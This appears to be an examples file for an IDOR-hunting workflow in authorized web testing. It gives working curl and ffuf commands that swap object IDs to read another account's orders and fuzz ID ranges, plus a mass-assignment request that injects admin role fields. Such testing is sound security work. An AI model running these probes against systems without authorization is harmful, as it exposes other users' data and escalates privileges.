# idor-hunt — Examples

Two test accounts: A (attacker view), B (victim). Target `app.target.com` in scope.

## Example 1 — Manual ID swap (curl)

```bash
D=target.com
OUT=outputs/vulns/$D
mkdir -p $OUT

# as A: create an order, note its id (e.g. 1042); as B: note B's order id (e.g. 2077)
# baseline as A on own object
curl -s -o /dev/null -w 'A on own:    %{http_code}\n' -b 'session=A' "https://app.$D/api/orders/1042"
# as A requesting B's object  -> the IDOR probe
curl -s -w '\nA on B:      %{http_code}\n' -b 'session=A' "https://app.$D/api/orders/2077" | tee /tmp/idor-probe.txt
grep -qE '2077|"email"' /tmp/idor-probe.txt && echo "POSSIBLE IDOR -> confirm foreign data" 

# same in JSON body
echo '{"orderId": 2077}' | curl -s -w '\n%{http_code}\n' -b 'session=A' \
  -H 'Content-Type: application/json' -X POST -d @- "https://app.$D/api/orders/view"
```

## Example 2 — Candidate list + small Intruder range

```bash
grep -Ei '(id|uuid|guid|user|order|invoice|doc|file|owner|tenant)=' outputs/enumeration/$D/params-per-endpoint.txt \
  | sort -u > $OUT/idor-candidates.txt

# Burp Intruder: positions on the ID, payloads = [1..30] + B's IDs, throttle 5 req/s off-peak
# or CLI equivalent with ffuf on a param:
ffuf -u "https://app.$D/api/orders/FUZZ" -w <(seq 2000 2100) -b 'session=A' \
  -mc 200 -rate 5 -t 5 -o $OUT/idor-range.json
jq -r '.url' $OUT/idor-range.json 2>/dev/null | head
```

## Example 3 — Mass assignment probe

```bash
# legitimate profile update as A, add role field
curl -s -w '\n%{http_code}\n' -b 'session=A' -X PUT "https://app.$D/api/me" \
  -H 'Content-Type: application/json' \
  -d '{"name":"A","role":"admin","is_admin":true}'
# then check whether privileged endpoints now pass -> broken-authz handoff
```

Log confirmed leads to `idor-leads.json` + `notes/session-<date>.md`.
